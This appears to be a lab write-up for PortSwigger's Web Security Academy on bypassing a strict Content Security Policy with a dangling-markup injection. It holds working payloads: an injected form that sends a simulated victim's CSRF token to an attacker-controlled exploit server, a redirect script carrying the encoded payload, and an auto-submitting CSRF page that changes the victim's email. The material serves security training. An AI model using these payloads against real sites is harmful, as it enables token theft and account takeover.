---
title: "Reflected XSS: Strict CSP and Dangling Markup | PortSwigger"
description: >-
  Reflected XSS Protected by a Very Strict CSP Attack by Dangling Markup notes
  for PortSwigger Web Security Academy labs, including exploitation workflow,
  payload testing, Burp Suite validation, and rem
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Reflected XSS Protected by a Very Strict CSP Attack by Dangling Markup

### Reflected XSS Protected by Very Strict CSP, with Dangling Markup Attack

#### Lab Objective

* Conduct an XSS attack that bypasses the CSP and exfils the CSRF token of a simulated user (via Burp Collaborator).
* Then use this token to change the victim's email address to `hacker@evil-user.net`.
* The vector visible to the victim must contain the word **Click** (e.g. `Click me`) to encourage it to click.
* Test account: `wiener:peter`.

#### Observations Initiales

* In the e-mail update form, adding `?email=` to the URL controls the value (`value`) of `email` input.

<figure><img src="../../.gitbook/assets/image (389).png" alt=""><figcaption></figcaption></figure>

The field is vulnerable to an injection of HTML tags (examples of testing):

* `test"><h1>test</h1>` → `<h1>` is injected and returned.

```html
test"><h1>test</h1>
```

<figure><img src="../../.gitbook/assets/image (390).png" alt="" width="422"><figcaption></figcaption></figure>

* `test"><script>alert(0)</script>` → `<script>` appears in the form but \*\* is not executed\*\*.

```javascript
test"><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/image (391).png" alt="" width="429"><figcaption></figcaption></figure>

The browser console indicates a security policy block:

{% hint style="danger" %}
Content-Security-Policy: The page's settings blocked an inline script (script-src-elem) from being executed because it violates the following directive: “script-src 'self'”
{% endhint %}

<figure><img src="../../.gitbook/assets/image (392).png" alt=""><figcaption></figcaption></figure>

Observed CSP header:

`content-security-policy`/ `default-src 'self';object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none';`

<figure><img src="../../.gitbook/assets/image (393).png" alt=""><figcaption></figcaption></figure>

#### Attack Strategy (dangling Markup)

* Instead of injecting a `<script>` (locked by the CSP), the current form is closed and a new form\*\* is created with the `action` attribute pointing to our exploit server (exploit server). This form contains a button called "Click Me" to encourage the user to click.

Example of an injection that closes the form and creates a new one (URL-encoded format in the redirect):

{% code overflow="wrap" %}
```javascript
test"></form><form class="login-form" name"change-email-form" action="https://exploit-0a0b002e04ca637f81f4ed8a01da00c2.exploit-server.net/exploit" method="GET"><button class="button" type="submit">Click me</button
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (394).png" alt=""><figcaption></figcaption></figure>

* By opening this link from the victim's machine (e.g. via redirect), if the victim clicks on the button, the CSRF token is sent in the URL to the exploit server and appears in the logs of the opposing server.

<figure><img src="../../.gitbook/assets/image (395).png" alt=""><figcaption></figcaption></figure>

#### Example of Injected Redirection (to Force User to Vulnerable Page with Payload)

* Injected Script on the attacking side to redirect the victim to the payload page (encoded URL):

```javascript
<script>
location="https://0a4100a704a163818169ee1c00f10037.web-security-academy.net/my-account?email=test%22%3E%3C/form%3E%3Cform%20class=%22login-form%22%20name%22change-email-form%22%20action=%22https://exploit-0a0b002e04ca637f81f4ed8a01da00c2.exploit-server.net/exploit%22%20method=%22GET%22%3E%3Cbutton%20class=%22button%22%20type=%22submit%22%3EClick%20me%3C/button"
</script>
```

* Once the victim is redirected and the button clicked, the CSRF token is found in the logs of the exploit server.

<figure><img src="../../.gitbook/assets/image (396).png" alt=""><figcaption></figcaption></figure>

#### Post-exfiltration Operation: Use of CSRF Token to Change Email

* After obtaining the CSRF token (from the logs of the exploit server), an HTML page is built that submits a POST to `/my-account/change-email` with:
* `email = hacker@evil-user.net`
* `CSRF = <token_obtenu>`

<figure><img src="../../.gitbook/assets/image (397).png" alt="" width="563"><figcaption></figcaption></figure>

Example of HTML PoC generated (by Burp or manually) to perform automated POST query

<figure><img src="../../.gitbook/assets/image (398).png" alt=""><figcaption></figcaption></figure>

```html
<html>
  <body>
    <form action="https://0a4100a704a163818169ee1c00f10037.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacker@evil-user.net" />
      <input type="hidden" name="csrf" value="L0joiDIMrKKrO7jkqiC6sLYR5MNEbUfu" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```
